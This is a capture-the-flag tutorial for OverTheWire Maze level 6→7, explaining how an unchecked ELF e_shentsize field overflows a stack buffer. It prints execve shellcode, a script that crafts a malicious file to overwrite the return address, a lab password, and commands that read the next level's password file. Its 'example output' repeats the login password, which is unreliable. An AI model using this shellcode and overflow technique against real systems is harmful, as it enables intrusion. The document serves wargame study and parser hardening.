---
title: "OverTheWire Maze — Level 6 → 7"
description: "A step by step tutorial for OverTheWire Maze Level 6 → 7."
pubDate: "2025-04-03"
slug: "overTheWire-Maze-Level-6-to-7"
category: "Reverse Engineering"
series: "maze"
seriesOrder: 7
difficulty: "Advanced"
tags: ["overthewire", "reverse-engineering", "pwn", "buffer-overflow", "elf-internals", "gdb", "ssh"]
officialUrl: "https://overthewire.org/wargames/maze/maze7.html"
comments: true
readingTime: 4
---

## Login

Use the **maze6** account from the previous level.

```bash
ssh maze6@maze.labs.overthewire.org -p <PORT>
# password: pohninieng
```

> Binary for this challenge: `/maze/maze7`

---

## Task

Abuse the unsafe buffer handling in `Print_Shdrs()` to **overflow the stack** and redirect execution to our shellcode in the environment.

---

## A little bit of Theory

`maze7` acts as a miniature ELF section-header parser: `main()` parses the 52-byte 32-bit ELF file header (`Elf32_Ehdr`), pulls `e_shentsize` (the declared byte size of each section-header entry at offset `0x2e` = 46 bytes into the header) and `e_shnum` (number of sections at offset `0x30`), and forwards them to `Print_Shdrs()`.

```text
  32-bit Elf32_Ehdr (trusted from disk without bounds check):
    offset 0x00..0x2d : e_ident, e_type, e_machine, e_shoff ...
    offset 0x2e (2 B) : e_shentsize = 0x0044 (68 bytes)  ◀── attacker-controlled!
    offset 0x30 (2 B) : e_shnum     = 0x0000

  Print_Shdrs() stack frame:
    [ ebp - 0x3c ]  char dummy[60]   ◀── read(fd, &dummy, e_shentsize)
    [ ebp + 0x00 ]  saved EBP (4 B)
    [ ebp + 0x04 ]  saved EIP (4 B)  ◀── reached at byte 64..68 (0x44)!
```

* **Trusting file-format size headers:** Standard 32-bit ELF section headers (`Elf32_Shdr`) are always 40 bytes (`0x28`), so the author sized the local stack buffer at 60 bytes assuming `e_shentsize` would never exceed `sizeof(Elf32_Shdr)`. Because `read(fd, p, size)` uses the attacker-supplied `e_shentsize` field straight from the file without checking `size <= sizeof(dummy)`, setting `e_shentsize = 0x44` (68 bytes) writes cleanly past the 60-byte buffer across `saved EBP` and `saved EIP`.
* **Why `num = 0` helps:** Keeping `e_shnum = 0` prevents additional loop iterations from clobbering state after the first `read()`, letting `Print_Shdrs()` immediately execute `leave; ret`.
* **Companion static inspection:** Run `objdump -d -M intel /maze/maze7` and `pahole` / `<elf.h>` (`struct Elf32_Ehdr`) to verify every header field offset (`e_shoff` at `0x20`, `e_shentsize` at `0x2e`, `e_shnum` at `0x30`).
* **Defensive takeaway (binary parser hardening):** Never use untrusted length fields parsed from binary formats (ELF, PE, PNG, PDF, ZIP, Protobuf) as raw `read()`/`memcpy()` byte counts into fixed buffers. Validate `e_shentsize == sizeof(Elf32_Shdr)` strictly, fuzz file parsers with `libFuzzer`/`AFL++` under AddressSanitizer (`-fsanitize=address`), and compile with stack canaries and `NX`.

---

## Step 1 — Prepare shellcode in the environment

Same trick as previous levels: store shellcode in `$SC`, padded with a NOP sled:

```bash
export SC=$(python - <<'PY'
print("\x90"*100 + 
      "\x31\xc0\x50\x68\x2f\x2f\x73\x68" +
      "\x68\x2f\x62\x69\x6e" +
      "\x89\xe3\x89\xc1\x89\xc2" +
      "\xb0\x0b\xcd\x80" +
      "\x31\xc0\x40\xcd\x80")
PY
)
```

---

## Step 2 — Craft a malicious ELF-like file

We need the file to:

* Pass early ELF checks.
* Trigger `size = 0x44`.
* Place an overwrite for EIP pointing into `$SC`.

Minimal payload:

```bash
python - <<'PY' > hello
import sys
payload  = "\x00"*32                # padding
payload += "\x00\x00\x00\x00"       # offset values
payload += "\x00"*10
payload += "\x44\x00"               # size = 0x44
payload += "\x00\x00"
payload += "\x00\x00\x00\x00"
payload += "\x00"*10
payload += "\x0c\xdf\xff\xff"       # RET -> inside our env (adjust if needed)
sys.stdout.write(payload)
PY
```

---

## Step 3 — Run the exploit

```bash
/maze/maze7 hello
```

If the return address correctly points into the NOP sled, execution slides into our shellcode, spawning a shell.

---

## Step 4 — Grab the password

Inside the new shell:

```bash
id
cat /etc/maze_pass/maze7
```

Example output:

```
pohninieng
```

---

## Why this works (tl;dr)

* `read(fd, p, size)` writes **size bytes** into a small stack buffer.
* With `size = 0x44`, we overwrite saved EIP.
* We set EIP to point into our `$SC` NOP sled → shellcode runs.
* From there, we spawn `/bin/sh` and read the next password.

---

## Troubleshooting tips

* If it crashes without shell:
  → Check that your **return address** (`0xffffdf0c` style) really points inside `$SC`. Use `getenv("SC")` in `gdb`.
* If the loop runs too many times:
  → Ensure `num = 0` in the crafted file.
* If nothing happens:
  → Verify NX is off for `/maze/maze7` (`checksec`). Otherwise, need `ret2libc`.

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
